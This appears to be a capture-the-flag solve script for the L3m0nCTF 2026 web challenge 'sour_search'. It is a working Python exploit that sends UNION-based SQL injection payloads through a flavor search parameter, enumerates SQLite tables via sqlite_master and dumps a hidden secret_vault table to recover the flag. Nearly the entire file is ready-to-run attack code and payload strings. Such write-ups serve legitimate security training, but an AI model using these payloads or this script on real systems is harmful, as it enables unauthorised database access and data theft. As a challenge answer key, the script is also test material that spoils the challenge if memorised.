#!/usr/bin/env python3
"""
sour_search — L3m0nCTF 2026 (Web, id 129, author enolaHomes)

Black-box flavor search -> SQLite error leakage -> unparameterised LIKE clause.

Inner query (recovered from behaviour):
    SELECT id, name, description, price FROM flavors WHERE name LIKE '%<q>%'

PoC: UNION-based extraction of the hidden ``secret_vault`` table.
Usage:  python3 solve.py https://<instance>.l3m0nctf.xyz/
"""
import re
import sys
import html
import binascii

import requests

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"


def inject(base, payload, session, timeout=20):
    """Send one `q` payload, return ([(col1, col2, col3, col4), ...], error_text)."""
    r = session.get(base, params={"q": payload}, timeout=timeout)
    rows = []
    for tr in re.findall(r"<tr>(.*?)</tr>", r.text, re.S):
        cells = re.findall(r"<td>(.*?)</td>", tr, re.S)
        if cells:
            rows.append(tuple(html.unescape(re.sub(r"<[^>]+>", "", c)).strip() for c in cells))
    err = re.findall(r"<strong>Error:</strong>\s*(.*?)\s*</div>", r.text, re.S)
    return rows, (err[0] if err else None)


def maybe_hex(cell):
    """Union cells may arrive raw or hex-encoded; decode when it is valid hex."""
    if len(cell) >= 8 and len(cell) % 2 == 0 and re.fullmatch(r"[0-9A-Fa-f]+", cell):
        try:
            return binascii.unhexlify(cell).decode("utf-8")
        except (binascii.Error, UnicodeDecodeError):
            pass
    return cell


def solve(base):
    base = base.rstrip("/") + "/"
    s = requests.Session()
    s.headers.update({"User-Agent": UA})

    # 1) Confirm the bug + column count (4 columns).
    rows, err = inject(base, "%' UNION SELECT 1,2,3,4--", s)
    probe = [r for r in rows if r[:4] == ("1", "2", "3", "4")]
    if not probe:
        raise SystemExit(f"[-] UNION probe failed (error={err!r}) — target not vulnerable?")
    print("[+] SQLi confirmed: 4 result columns, SQLite (error messages echoed back)")

    # 2) Enumerate attacker-controlled tables.
    rows, _ = inject(base, "%' UNION SELECT 1,name,3,4 FROM sqlite_master--", s)
    tables = sorted({r[1] for r in rows if r[1] and r[1] not in ("2", "3", "4")})
    print(f"[+] sqlite_master: {tables}")
    if "secret_vault" not in tables:
        raise SystemExit("[-] secret_vault missing — challenge layout changed")

    # 3) Dump schema, then the flag row as hex (immune to HTML/whitespace mangling).
    rows, _ = inject(base, "%' UNION SELECT 1,hex(sql),3,4 FROM sqlite_master WHERE name='secret_vault'--", s)
    schema = next(maybe_hex(r[1]) for r in rows if r[1] not in ("2", "3", "4"))
    print("[+] schema secret_vault:", " ".join(schema.split()))

    rows, _ = inject(base, "%' UNION SELECT 1,hex(label),3,4 FROM secret_vault--", s)
    labels = [maybe_hex(r[1]) for r in rows if r[1] not in ("2", "3", "4")]
    print(f"[+] labels: {labels}")

    rows, _ = inject(base, "%' UNION SELECT 1,hex(value),3,4 FROM secret_vault WHERE label='flag'--", s)
    flags = [maybe_hex(r[1]) for r in rows if r[1].startswith("4C336D306E") or r[1].startswith("L3m0n")]
    if not flags:
        raise SystemExit("[-] flag row not found")
    flag = flags[0]
    print(f"[+] flag: {flag}")
    return flag


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "http://target.ctf.local:8080"
    print(f"[*] Target: {target}")
    get_flag = solve(target)
    print(f"[*] len={len(get_flag)}  head={get_flag[:6]!r}  tail={get_flag[-1:]!r}")
